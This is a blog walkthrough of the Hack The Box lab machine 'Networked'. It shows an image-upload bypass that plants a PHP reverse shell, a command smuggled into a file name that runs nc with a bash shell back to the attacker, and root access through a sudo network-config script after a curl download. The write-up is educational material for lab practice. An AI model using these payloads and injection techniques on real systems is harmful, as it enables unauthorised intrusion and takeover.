---
title: "Hackthebox Networked Walkthrough"
description: "Hackthebox Networked Walkthrough"
date: 2026-12-07 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Networked,Walkthrough,Linux]
image :
    path : /assets/img/networked/banner.png
---

- Networked is a Linux Easy Level Machine . it exposes an upload page that only checks the extension and the magic bytes , so i upload a php reverse shell disguised as a png and get a shell as apache . a root cron runs a php script that passes the uploaded file name straight to a command , so i craft a malicious file name to get a shell as guly , and then guly can run a network script as root that reads my input into a config file , which i abuse to run my own script as root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Networked]
└─$ nmap -sC -sV -p- 10.129.3.67 --min-rate=5000 -oN networked.nmap
PORT    STATE  SERVICE VERSION
22/tcp  open   ssh     OpenSSH 7.4 (protocol 2.0)
80/tcp  open   http    Apache httpd 2.4.6 ((CentOS) PHP/5.4.16)
443/tcp closed https
```

- so ssh and an apache webserver with php .

![](/assets/img/networked/20260105091114.png)

- i ran feroxbuster and found a `backup` and an `uploads` directory , both listable .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Networked]
└─$ feroxbuster --url http://10.129.3.67/
301      GET        7l       20w      234c http://10.129.3.67/backup => http://10.129.3.67/backup/
301      GET        7l       20w      235c http://10.129.3.67/uploads => http://10.129.3.67/uploads/
```

![](/assets/img/networked/20260105091401.png)

![](/assets/img/networked/20260105091434.png)

- the backup folder held the php source of the app . the upload.php checks the file extension against an image list and also validates the content , but it only looks at the extension suffix and the magic bytes .

```php
list ($foo,$ext) = getnameUpload($myFile["name"]);
$validext = array('.jpg', '.png', '.gif', '.jpeg');
$valid = false;
foreach ($validext as $vext) {
  if (substr_compare($myFile["name"], $vext, -strlen($vext)) === 0) {
    $valid = true;
  }
}
```

![](/assets/img/networked/20260105093717.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- so i took the pentestmonkey php reverse shell , added a GIF magic header , and named the file `shell.php.png` so it passes the extension check while still being parsed as php .

![](/assets/img/networked/20260105094450.png)

![](/assets/img/networked/20260105094744.png)

![](/assets/img/networked/20260105094821.png)

![](/assets/img/networked/20260105095023.png)

```
POST /upload.php HTTP/1.1
Content-Disposition: form-data; name="myFile"; filename="shell.php.png."
Content-Type: application/octet-stream

GIF89a;
<?php
// php-reverse-shell
```

- browsing to the uploaded file in the uploads folder fired the shell and i caught it with penelope as apache .

![](/assets/img/networked/20260105095205.png)

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Networked]
└─$ penelope -p 8888
[+] Got reverse shell from networked.htb~10.129.3.67-Linux-x86_64 😍️ Assigned SessionID <1>
bash-4.2$ whoami
apache
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- in guly home there was a cron script and the crontab that runs it every three minutes . the script scans the uploads folder and passes each file name into `exec` and `mail` without sanitizing it .

```
bash-4.2$ cat check_attack.php
foreach ($files as $key => $value) {
  list ($name,$ext) = getnameCheck($value);
  $check = check_ip($name,$value);
  if (!($check[0])) {
    exec("rm -f $logpath");
    exec("nohup /bin/rm -f $path$value > /dev/null 2>&1 &");
    mail($to, $msg, $msg, $headers, "-F$value");
  }
}
bash-4.2$ cat crontab.guly
*/3 * * * * php /home/guly/check_attack.php
```

- so i created a file in the uploads folder whose name is a command injection payload , and when the cron ran it as guly it gave me a shell back .

```
bash-4.2$ cd /var/www/html/uploads
bash-4.2$ touch 'something;nc 10.10.14.50 1234 -c bash'
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Networked]
└─$ penelope -p 1234
[+] Got reverse shell from networked.htb~10.129.3.67-Linux-x86_64 😍️ Assigned SessionID <1>
[guly@networked ~]$ whoami
guly
[guly@networked ~]$ cat user.txt
```

- guly can run a network config script as root . it reads input for a few interface variables and appends them to a config file , validating against a regex .

```
[guly@networked ~]$ cat /usr/local/sbin/changename.sh
#!/bin/bash -p
regexp="^[a-zA-Z0-9_\ /-]+$"
for var in NAME PROXY_METHOD BROWSER_ONLY BOOTPROTO; do
	echo "interface $var:"
	read x
	...
	echo $var=$x >> /etc/sysconfig/network-scripts/ifcfg-guly
done
```

- the regex allows spaces , so i gave the NAME value a space followed by the path to my own script . bash treats the appended `NAME=guly0 /home/guly/shell` line as a command when the interface is brought up and runs my script as root .

```
[guly@networked ~]$ curl -o shell.sh http://10.10.14.50:8000/shell.sh
[guly@networked ~]$ mv shell.sh shell
[guly@networked ~]$ chmod +x /home/guly/shell
[guly@networked ~]$ sudo /usr/local/sbin/changename.sh
interface NAME:
guly0 /home/guly/shell
interface PROXY_METHOD:
none
interface BROWSER_ONLY:
no
interface BOOTPROTO:
dhcp
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Networked]
└─$ penelope -p 2323
[+] Got reverse shell from networked.htb~10.129.3.67-Linux-x86_64 😍️ Assigned SessionID <1>
[root@networked network-scripts]# cat /root/root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
